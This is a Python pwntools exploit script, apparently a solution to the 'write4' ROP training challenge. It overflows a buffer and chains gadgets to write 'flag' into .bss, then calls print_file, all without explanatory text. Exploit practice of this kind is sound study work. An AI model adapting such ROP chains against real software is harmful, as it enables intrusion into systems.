#!/usr/bin/env python3
from pwn import *

exe = ELF('./write4', checksec=False)
libc = ELF('./libwrite4.so', checksec=False)
# ld = ELF('./ld-linux-x86-64.so.2', checksec=False)
context.binary = exe

info = lambda msg: log.info(msg)
s = lambda data, proc=None: proc.send(data) if proc else p.send(data)
sa = lambda msg, data, proc=None: proc.sendafter(msg, data) if proc else p.sendafter(msg, data)
sl = lambda data, proc=None: proc.sendline(data) if proc else p.sendline(data)
sla = lambda msg, data, proc=None: proc.sendlineafter(msg, data) if proc else p.sendlineafter(msg, data)
sn = lambda num, proc=None: proc.send(str(num).encode()) if proc else p.send(str(num).encode())
sna = lambda msg, num, proc=None: proc.sendafter(msg, str(num).encode()) if proc else p.sendafter(msg, str(num).encode())
sln = lambda num, proc=None: proc.sendline(str(num).encode()) if proc else p.sendline(str(num).encode())
slna = lambda msg, num, proc=None: proc.sendlineafter(msg, str(num).encode()) if proc else p.sendlineafter(msg, str(num).encode())

def GDB():
    if not args.REMOTE:
        gdb.attach(p, gdbscript="""
            b *main
            
        """)
        

if args.REMOTE:
    p = remote('host', 1337)
else:
    p = process(exe.path)

GDB()
bss = 0x0000000000601a00
mov_r14_r15= 0x0000000000400628 #mov QWORD[r14],r15 ret
pop_14_15= 0x0000000000400690
pop_rdi = 0x0000000000400693
payload = b'A'*0x28
payload += p64(pop_14_15)
payload += p64(bss)
payload += (b'flag').ljust(8,b'\x00')
payload += p64(mov_r14_r15)
payload += p64(pop_rdi)
payload += p64(bss)
payload += p64(exe.sym.print_file)
sla(b'> ',payload)
p.interactive()
